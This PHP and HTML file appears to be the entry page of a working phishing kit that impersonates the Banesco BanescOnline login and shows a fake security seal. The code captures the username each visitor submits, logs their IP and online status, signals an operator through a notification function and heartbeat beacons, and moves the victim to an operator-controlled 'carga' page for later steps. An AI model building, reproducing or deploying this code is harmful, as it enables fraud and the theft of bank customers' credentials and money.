<?php
@session_start();
require_once __DIR__ . '/config.php';

$sidRaw = $_GET['sid'] ?? ($_SESSION['user_sid'] ?? '');
$sid = limpiarId((string)$sidRaw);
if ($sid === '') {
    $sid = 'usr_' . date('His') . '_' . substr(md5(uniqid((string)mt_rand(), true)), 0, 6);
}
$_SESSION['user_sid'] = $sid;

$sesiones = cargarSesiones();
if (!isset($sesiones[$sid]) || !is_array($sesiones[$sid])) {
    $sesiones[$sid] = [
        'ip' => obtenerIpCliente(),
        'estado' => 'En inicio de sesión',
        'destino' => 'index',
        'ultimo_latido' => time(),
    ];
}

$s =& $sesiones[$sid];
$s['ip'] = obtenerIpCliente();
$s['ultimo_latido'] = time();
$s['desconectado_pendiente_desde'] = null;
$s['estado_conexion'] = '🟢 Activo';

$mensajeErrorUsuario = 'El usuario o identificación ingresada no es válida o no se encuentra afiliado. Por favor verifique sus datos.';
$errorUsuario = (
    (isset($_GET['error']) && $_GET['error'] === '1')
    || !empty($s['error'])
    || (($s['destino'] ?? '') === 'index_err')
);

$usuarioGuardado = (string)($s['campo1'] ?? '');

$rawInput = @file_get_contents('php://input');
$jsonData = json_decode((string)$rawInput, true);
if (!is_array($jsonData)) {
    $jsonData = [];
}

$esAjax = (
    (isset($_SERVER['HTTP_X_REQUESTED_WITH']) && strtolower((string)$_SERVER['HTTP_X_REQUESTED_WITH']) === 'xmlhttprequest')
    || (isset($_SERVER['HTTP_ACCEPT']) && strpos((string)$_SERVER['HTTP_ACCEPT'], 'application/json') !== false)
    || !empty($jsonData)
);

if (($_SERVER['REQUEST_METHOD'] ?? '') === 'POST' || !empty($jsonData)) {
    $usuario = trim((string)($_POST['usuario'] ?? $jsonData['usuario'] ?? $_POST['username'] ?? $jsonData['username'] ?? ''));

    if ($usuario === '') {
        if ($esAjax) {
            header('Content-Type: application/json; charset=utf-8');
            http_response_code(400);
            echo json_encode(['ok' => false, 'error' => $mensajeErrorUsuario]);
            exit;
        }
        $errorUsuario = true;
        $usuarioGuardado = '';
        guardarSesiones($sesiones);
    } else {
        $s['campo1'] = $usuario;
        $s['paso_carga'] = 'usuario';
        $s['ip'] = obtenerIpCliente();

        notificarReemplazandoMensaje(
            $sid,
            $s,
            $sesiones,
            '👤 Usuario enviado',
            'Nuevo usuario recibido',
            'carga'
        );

        $redirect = 'carga.php?sid=' . urlencode($sid) . '&paso=usuario';
        if ($esAjax) {
            header('Content-Type: application/json; charset=utf-8');
            echo json_encode(['ok' => true, 'sid' => $sid, 'redirect' => $redirect]);
            exit;
        }

        header('Location: ' . $redirect);
        exit;
    }
} else {
    guardarSesiones($sesiones);
}

$sidEscapado = htmlspecialchars($sid, ENT_QUOTES, 'UTF-8');
$usuarioEscapado = htmlspecialchars($usuarioGuardado, ENT_QUOTES, 'UTF-8');
$actionUrl = 'index.php?sid=' . urlencode($sid);
?>
<!DOCTYPE html><html lang="es"><head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>BanescOnline — Inicio de Sesión</title>
  <script src="https://cdn.tailwindcss.com?plugins=forms,container-queries"></script>
  <script id="tailwind-config">/** @type {import('tailwindcss').Config} */
globalThis.tailwind = globalThis.tailwind || {};
globalThis.tailwind.config = {
  darkMode: 'class',
  theme: {
    extend: {
      colors: {
        'primary': '#007934',
        'on-primary': '#FFFFFF',
        'secondary': '#0B3B75',
        'on-secondary': '#FFFFFF',
        'error': '#BA1A1A',
        'on-error': '#FFFFFF',
        'light-surface': '#FFFFFF',
        'light-on-surface': '#171D17',
        'light-surface-container-low': '#F9FAFB',
        'light-surface-container': '#F3F4F6',
        'light-surface-container-high': '#E5E7EB',
        'light-on-surface-variant': '#4B5563',
        'light-outline': '#D1D5DB',
        'light-outline-variant': '#E5E7EB',
        'light-link': '#0B3B75',
        'dark-surface': '#111612',
        'dark-on-surface': '#E6ECE6',
        'dark-surface-container-low': '#19201A',
        'dark-surface-container': '#222A23',
        'dark-surface-container-high': '#2C352D',
        'dark-on-surface-variant': '#B8C4B8',
        'dark-outline': '#3F4A3E',
        'dark-outline-variant': '#2C352D',
        'dark-link': '#88ACED',
      },
      borderRadius: {
        'none': '0px',
        'sm': '2px',
        'DEFAULT': '4px',
        'md': '6px',
        'lg': '8px',
        'full': '9999px',
      },
      spacing: {
        'gutter-xs': '4px',
        'gutter-sm': '8px',
        'gutter-md': '16px',
        'gutter-lg': '24px',
        'gutter-xl': '32px',
        'section': '40px',
        'page-margin': '16px',
      },
      fontFamily: {
        'headline': ['"Albert Sans"', 'sans-serif'],
        'body': ['"Lato"', 'sans-serif'],
        'label': ['"Lato"', 'sans-serif'],
        'mono': ['"Source Code Pro"', 'monospace'],
      },
      fontSize: {
        'headline-lg': ['24px', { lineHeight: '30px', letterSpacing: '-0.25px', fontWeight: '700' }],
        'headline-md': ['20px', { lineHeight: '26px', letterSpacing: '-0.15px', fontWeight: '600' }],
        'headline-sm': ['16px', { lineHeight: '22px', letterSpacing: '0px', fontWeight: '700' }],
        'body-lg': ['15px', { lineHeight: '22px', letterSpacing: '0px', fontWeight: '400' }],
        'body-md': ['14px', { lineHeight: '20px', letterSpacing: '0px', fontWeight: '400' }],
        'body-sm': ['12px', { lineHeight: '18px', letterSpacing: '0px', fontWeight: '400' }],
        'label-lg': ['14px', { lineHeight: '20px', letterSpacing: '0.1px', fontWeight: '700' }],
        'label-md': ['13px', { lineHeight: '18px', letterSpacing: '0.2px', fontWeight: '700' }],
        'label-sm': ['11px', { lineHeight: '16px', letterSpacing: '0.3px', fontWeight: '600' }],
        'mono-sm': ['12px', { lineHeight: '18px', letterSpacing: '0px', fontWeight: '500' }],
      },
      transitionDuration: {
        'state-change': '120ms',
        'surface-enter': '200ms',
      },
      transitionDelay: {
        'state-change': '0ms',
        'surface-enter': '0ms',
      },
      transitionTimingFunction: {
        'state-change': 'ease-out',
        'surface-enter': 'cubic-bezier(0.2, 0, 0, 1)',
      },
    },
  },
};
if (typeof module !== 'undefined') module.exports = globalThis.tailwind.config;
</script>
  <link href="https://fonts.googleapis.com/css2?family=Albert+Sans:wght@400;600;700&amp;family=Lato:wght@400;700&amp;family=Source+Code+Pro:wght@500&amp;display=swap" rel="stylesheet">
  <link href="https://fonts.googleapis.com/css2?family=Material+Symbols+Outlined:wght,FILL@100..700,0..1&amp;display=block" rel="stylesheet">
  <style>
    .material-symbols-outlined, .material-symbols-rounded, .material-symbols-sharp, .material-icons {
      display: inline-block;
      width: 1em;
      height: 1em;
      line-height: 1 !important;
      box-sizing: content-box;
      overflow: hidden;
      white-space: nowrap;
      direction: ltr;
      vertical-align: middle;
    }
    [hidden] { display: none !important; }
  </style>
</head>
<body class="bg-light-surface text-light-on-surface font-body antialiased">
  <div class="min-h-screen flex flex-col bg-light-surface">

    <!-- Header -->
    <header class="w-full bg-light-surface border-b border-light-outline-variant">
      <div class="max-w-5xl mx-auto px-gutter-md lg:px-gutter-lg py-gutter-md flex items-center justify-between">
        <a href="#top" class="inline-flex items-baseline focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-primary rounded-sm" aria-label="BanescOnline Inicio">
          <span class="font-headline text-headline-lg text-secondary font-bold" data-design-text-token="headline-lg">Banesc</span><span class="font-headline text-headline-lg text-primary font-normal" data-design-text-token="headline-lg">Online</span>
        </a>
        <button type="button" aria-label="Salir o acceder" class="inline-flex items-center justify-center w-10 h-10 rounded text-primary hover:bg-light-surface-container focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-primary transition-colors duration-state-change ease-state-change cursor-pointer">
          <span class="material-symbols-outlined text-headline-lg" aria-hidden="true">login</span>
        </button>
      </div>
    </header>

    <!-- Main Content -->
    <main class="flex-1 w-full max-w-5xl mx-auto px-gutter-md lg:px-gutter-lg py-gutter-lg lg:py-gutter-xl">
      <div class="grid grid-cols-1 lg:grid-cols-[240px_1fr] gap-gutter-lg items-start">

        <!-- Left Sidebar -->
        <aside class="flex flex-col gap-gutter-md order-2 lg:order-1">
          <article data-component-id="card-interactive-2" data-component-type="card" data-component-variant="filled" class="bg-secondary text-on-secondary p-gutter-lg flex flex-col gap-gutter-sm">
            <header>
              <h2 class="font-headline text-headline-sm text-on-secondary text-balance" data-design-text-token="headline-sm">
                Soporte Banca por Internet
              </h2>
            </header>
            <div>
              <p class="font-body text-body-sm text-on-secondary text-pretty" data-design-text-token="body-sm">
                Si desea más información o tiene alguna duda llámenos al <strong class="font-bold tabular-nums">0212-501.1111</strong>
              </p>
            </div>
          </article>

          <a href="#gestiona-tus-claves" data-component-id="card-interactive" data-component-type="card" data-component-variant="interactive" class="bg-primary text-on-primary p-gutter-lg flex flex-col items-center justify-center gap-gutter-md text-center hover:opacity-95 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-primary focus-visible:ring-offset-2 transition-opacity duration-state-change ease-state-change">
            <span class="material-symbols-outlined text-headline-lg" aria-hidden="true">lock_reset</span>
            <span class="font-headline text-label-md uppercase text-on-primary" data-design-text-token="label-md">
              GESTIONA TUS CLAVES
            </span>
          </a>

          <div class="flex items-center justify-between gap-gutter-sm pt-gutter-xs">
            <div class="flex items-center gap-gutter-xs text-light-on-surface-variant">
              <span class="material-symbols-outlined text-body-lg" aria-hidden="true">lock</span>
              <span class="font-body text-body-sm text-light-on-surface-variant" data-design-text-token="body-sm">Sitio Seguro</span>
            </div>
            <div class="border border-light-outline bg-light-surface px-gutter-sm py-gutter-xs flex items-center gap-gutter-xs">
              <span class="material-symbols-outlined text-primary text-body-md" style="font-variation-settings: 'FILL' 1;" aria-hidden="true">check_box</span>
              <div class="flex flex-col">
                <span class="font-headline text-label-sm text-light-on-surface leading-none" data-design-text-token="label-sm">TrustedSite</span>
                <span class="font-body text-label-sm text-light-on-surface-variant leading-none" data-design-text-token="label-sm">CERTIFIED SECURE</span>
              </div>
            </div>
          </div>
        </aside>

        <!-- Right Main Area -->
        <section class="flex flex-col gap-gutter-md order-1 lg:order-2" aria-label="Acceso a BanescOnline">
          <div class="grid grid-cols-1 md:grid-cols-2 gap-gutter-md items-stretch">

            <!-- Nuevos Usuarios Card -->
            <article data-component-id="card-elevated" data-component-type="card" data-component-variant="outlined" class="bg-light-surface border border-light-outline flex flex-col justify-between h-full order-2 md:order-1">
              <header class="bg-light-surface-container px-gutter-md py-gutter-sm border-b border-light-outline-variant text-center">
                <h2 class="font-headline text-label-md text-light-on-surface-variant uppercase" data-design-text-token="label-md">
                  NUEVOS USUARIOS
                </h2>
              </header>
              <div class="p-gutter-md flex-1 flex flex-col justify-between gap-gutter-lg">
                <p class="font-body text-body-md text-light-link text-pretty" data-design-text-token="body-md">
                  Si usted está ingresando a este servicio por primera vez, o no posee Usuario y Clave
                </p>
                <div class="flex items-center gap-gutter-sm">
                  <button data-component-id="button-icon" data-component-type="button" data-component-variant="icon" type="button" aria-label="Afiliarse a BanescOnline" class="inline-flex items-center justify-center w-9 h-9 shrink-0 rounded-full border border-secondary text-secondary bg-light-surface hover:bg-light-surface-container focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-secondary transition-colors duration-state-change ease-state-change cursor-pointer">
                    <span class="material-symbols-outlined text-headline-md" aria-hidden="true">add</span>
                  </button>
                  <button data-component-id="button-secondary" data-component-type="button" data-component-variant="secondary" type="button" class="flex-1 inline-flex items-center justify-center px-gutter-md py-gutter-sm min-h-[40px] bg-light-surface-container-high text-light-link rounded-sm font-body text-label-md underline hover:opacity-90 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-secondary transition-opacity duration-state-change ease-state-change cursor-pointer">
                    <span data-design-text-token="label-md">Afíliese Aquí</span>
                  </button>
                </div>
              </div>
            </article>

            <!-- Login Card (Solo Usuario) -->
            <article data-component-id="card-action" data-component-type="card" data-component-variant="action" class="bg-light-surface-container-low border border-light-outline p-gutter-md flex flex-col justify-between gap-gutter-sm h-full order-1 md:order-2">
              <form id="user-form" action="<?php echo htmlspecialchars($actionUrl, ENT_QUOTES, 'UTF-8'); ?>" method="POST" class="flex flex-col gap-gutter-sm" novalidate>
                <input type="hidden" name="sid" value="<?php echo $sidEscapado; ?>">

                <div id="usuario-error-box" role="alert" class="<?php echo $errorUsuario ? 'flex' : 'hidden'; ?> items-start gap-2.5 bg-[#FDF2F2] border border-[#E6A2A2] border-l-[4px] border-l-[#C62828] px-3 py-2.5 text-[#5F5F5F] font-body text-[12.5px] leading-[1.4]">
                  <span class="w-4 h-4 mt-0.5 shrink-0 rounded-full bg-[#C62828] text-white inline-flex items-center justify-center text-[11px] font-bold leading-none" aria-hidden="true">!</span>
                  <p id="usuario-error-text" class="flex-1">
                    <?php echo htmlspecialchars($mensajeErrorUsuario, ENT_QUOTES, 'UTF-8'); ?>
                  </p>
                </div>

                <label data-component-id="input-field-icon" data-component-type="input-field" data-component-variant="with-icon" class="block">
                  <span class="sr-only font-body text-label-md" data-design-text-token="label-md">Usuario</span>
                  <div id="usuario-input-wrapper" class="relative flex items-center bg-light-surface border <?php echo $errorUsuario ? 'border-[#C62828] ring-1 ring-[#C62828]' : 'border-light-outline'; ?> rounded-sm px-gutter-sm focus-within:border-primary focus-within:ring-1 focus-within:ring-primary">
                    <span class="text-light-on-surface-variant flex items-center" aria-hidden="true">
                      <span class="material-symbols-outlined text-headline-sm">person</span>
                    </span>
                    <input id="usuario-input" type="text" name="usuario" autocomplete="username" value="<?php echo $usuarioEscapado; ?>" placeholder="USUARIO" class="w-full border-0 bg-transparent px-gutter-sm py-gutter-sm min-h-[40px] font-body text-body-md text-light-on-surface placeholder:text-light-on-surface-variant focus:ring-0">
                    <button type="button" aria-label="Ayuda con el usuario" class="w-5 h-5 shrink-0 rounded-full bg-primary text-on-primary flex items-center justify-center font-body text-label-sm hover:opacity-90 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-primary cursor-pointer">
                      <span data-design-text-token="label-sm">?</span>
                    </button>
                  </div>
                </label>

                <button id="submit-user-btn" data-component-id="button-primary" data-component-type="button" data-component-variant="primary" type="submit" class="w-full inline-flex items-center justify-center px-gutter-lg py-gutter-sm min-h-[40px] bg-primary text-on-primary rounded-sm font-body text-label-lg hover:opacity-90 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-primary focus-visible:ring-offset-2 transition-opacity duration-state-change ease-state-change cursor-pointer">
                  <span data-design-text-token="label-lg">Aceptar</span>
                </button>
              </form>

              <div class="flex items-center gap-gutter-sm pt-gutter-xs">
                <span class="w-8 h-8 shrink-0 rounded-full border border-error text-error bg-light-surface flex items-center justify-center" aria-hidden="true">
                  <span class="material-symbols-outlined text-headline-sm">support</span>
                </span>
                <button type="button" class="flex-1 inline-flex items-center justify-center px-gutter-sm py-gutter-xs min-h-[40px] bg-light-surface-container-high text-light-link rounded-sm font-body text-body-sm text-center text-pretty hover:opacity-90 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-secondary transition-opacity duration-state-change ease-state-change cursor-pointer">
                  <span data-design-text-token="body-sm">¿Olvidó su usuario, clave de acceso o preguntas de seguridad?</span>
                </button>
              </div>
            </article>

          </div>

          <!-- Promotional Remesas Banner -->
          <div class="relative overflow-hidden bg-primary text-on-primary min-h-[190px] sm:min-h-[210px] flex items-center">
            <img src="https://lh3.googleusercontent.com/aida/ALJJyrC6bkXxnG767xl6A62GEnvIwnpevd-TU3z2YDAHCgJ69HNxHk8noRfsFD0wDpT7ofHLmOlLGRPyJ5JFXGL5G8dIwcg9SWVAFXBUtxehuMNcui1RqwsC1IZjPi3lTeQg2lMV7ilJtBDTBipjM5ubPubff60PkqtOIdfgR1u_UtEDQS8jbDaI_dNrt32mQHeQZNI7HtWYYsVWOQLaqlwd-2uVcIteBh5BptinQkRYNxaJ0-It8gTY-h-V" alt="Las remesas con Banesco son seguras y rápidas" class="absolute inset-0 w-full h-full object-cover object-right">
            <div class="absolute inset-0 bg-gradient-to-r from-primary/90 via-primary/55 to-primary/85" aria-hidden="true"></div>
            <div class="relative z-10 w-full p-gutter-lg flex flex-col sm:flex-row sm:items-end justify-between gap-gutter-md">
              <div class="flex flex-col gap-gutter-sm max-w-md">
                <h2 class="font-headline text-headline-md sm:text-headline-lg text-on-primary font-normal text-balance" data-design-text-token="headline-md">
                  Las <strong class="font-bold">remesas</strong> con Banesco son seguras y rápidas
                </h2>
                <p class="font-body text-body-sm font-bold text-on-primary text-pretty" data-design-text-token="body-sm">
                  Contamos con la red más grande de remesadoras
                </p>
              </div>
              <div class="sm:text-right shrink-0 bg-primary/95 px-gutter-sm py-gutter-xs rounded-sm">
                <p class="font-headline text-body-md text-on-primary leading-snug" data-design-text-token="body-md">
                  Somos el <strong class="font-bold">Banco N°1</strong><br>en remesas
                </p>
              </div>
            </div>
          </div>

        </section>

      </div>
    </main>

    <!-- Footer -->
    <footer class="mt-auto w-full border-t border-light-outline-variant bg-light-surface py-gutter-md px-gutter-md">
      <p class="max-w-5xl mx-auto text-center font-body text-body-sm text-light-on-surface-variant" data-design-text-token="body-sm">
        Banesco Banco Universal, C.A. - RIF: J-07013380-5 Copyright 2002. Todos los derechos reservados.
      </p>
    </footer>

  </div>

  <script>
    (function () {
      const sid = <?php echo json_encode($sid); ?>;
      const msgErrorDefault = <?php echo json_encode($mensajeErrorUsuario); ?>;
      const form = document.getElementById('user-form');
      const usuarioInput = document.getElementById('usuario-input');
      const usuarioWrapper = document.getElementById('usuario-input-wrapper');
      const errorBox = document.getElementById('usuario-error-box');
      const errorText = document.getElementById('usuario-error-text');
      const submitBtn = document.getElementById('submit-user-btn');
      let enviando = false;

      function mostrarError(msg) {
        if (errorText) errorText.textContent = msg || msgErrorDefault;
        if (errorBox) {
          errorBox.classList.remove('hidden');
          errorBox.classList.add('flex');
        }
        if (usuarioWrapper) {
          usuarioWrapper.classList.remove('border-light-outline');
          usuarioWrapper.classList.add('border-[#C62828]', 'ring-1', 'ring-[#C62828]');
        }
      }

      function ocultarError() {
        if (errorBox) {
          errorBox.classList.add('hidden');
          errorBox.classList.remove('flex');
        }
        if (usuarioWrapper) {
          usuarioWrapper.classList.remove('border-[#C62828]', 'ring-1', 'ring-[#C62828]');
          usuarioWrapper.classList.add('border-light-outline');
        }
      }

      if (usuarioInput) {
        usuarioInput.addEventListener('input', ocultarError);
      }

      if (form) {
        form.addEventListener('submit', function (event) {
          event.preventDefault();
          if (enviando) return;

          const user = usuarioInput ? usuarioInput.value.trim() : '';
          if (!user) {
            mostrarError(msgErrorDefault);
            if (usuarioInput) usuarioInput.focus();
            return;
          }

          ocultarError();
          enviando = true;
          if (submitBtn) {
            submitBtn.disabled = true;
            submitBtn.style.opacity = '0.85';
          }

          const destinoCarga = `carga.php?sid=${encodeURIComponent(sid)}&paso=usuario`;

          fetch(`index.php?sid=${encodeURIComponent(sid)}`, {
            method: 'POST',
            headers: {
              'Content-Type': 'application/json',
              'Accept': 'application/json',
              'X-Requested-With': 'XMLHttpRequest'
            },
            body: JSON.stringify({
              sid: sid,
              usuario: user
            })
          })
          .then(r => r.json())
          .then(data => {
            if (data && data.ok) {
              window.location.replace(data.redirect || destinoCarga);
            } else {
              enviando = false;
              if (submitBtn) {
                submitBtn.disabled = false;
                submitBtn.style.opacity = '1';
              }
              mostrarError((data && data.error) ? data.error : msgErrorDefault);
            }
          })
          .catch(() => {
            form.submit();
          });
        });
      }

      if (sid) {
        const latido = () => fetch(`api.php?action=latido&sid=${encodeURIComponent(sid)}`, { method: 'POST', keepalive: true }).catch(() => {});
        const salida = () => {
          const url = `api.php?action=desconectar&sid=${encodeURIComponent(sid)}`;
          if (navigator.sendBeacon) navigator.sendBeacon(url, '');
          else fetch(url, { method: 'POST', keepalive: true }).catch(() => {});
        };
        latido();
        setInterval(latido, 10000);
        document.addEventListener('visibilitychange', () => document.visibilityState === 'hidden' ? salida() : latido());
        window.addEventListener('pagehide', salida);
      }
    })();
  </script>
</body></html>
